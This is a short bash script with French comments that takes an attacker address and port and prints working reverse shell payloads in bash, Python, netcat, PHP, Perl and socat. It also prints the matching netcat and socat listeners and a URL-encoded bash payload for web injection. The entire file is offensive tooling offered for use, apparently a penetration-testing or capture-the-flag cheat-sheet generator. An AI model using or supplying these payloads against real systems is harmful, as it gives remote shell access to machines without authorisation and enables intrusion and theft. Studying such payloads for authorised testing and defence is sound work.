#!/bin/bash

# Script de reverse shell simple
# Usage: ./reverse_shell.sh <LHOST> <LPORT>

if [ $# -ne 2 ]; then
    echo "Usage: $0 <LHOST> <LPORT>"
    echo "Exemple: $0 10.9.x.x 4444"
    exit 1
fi

LHOST=$1
LPORT=$2

echo "=== REVERSE SHELL PAYLOADS ==="
echo ""

echo "1. Bash:"
echo "bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1"
echo ""

echo "2. Python:"
echo "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$LHOST\",$LPORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
echo ""

echo "3. Netcat:"
echo "nc -e /bin/sh $LHOST $LPORT"
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $LHOST $LPORT >/tmp/f"
echo ""

echo "4. PHP:"
echo "php -r '\$sock=fsockopen(\"$LHOST\",$LPORT);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
echo ""

echo "5. Perl:"
echo "perl -e 'use Socket;\$i=\"$LHOST\";\$p=$LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
echo ""

echo "6. Socat:"
echo "socat tcp-connect:$LHOST:$LPORT exec:/bin/sh,pty,stderr,setsid,sigint,sane"
echo ""

echo "=== LISTENERS ==="
echo ""
echo "Netcat listener:"
echo "nc -lvnp $LPORT"
echo ""
echo "Socat listener:"
echo "socat file:\`tty\`,raw,echo=0 tcp-listen:$LPORT"
echo ""

echo "=== URL ENCODED (pour web) ==="
echo ""
echo "Bash URL encoded:"
echo "bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F$LHOST%2F$LPORT%200%3E%261"
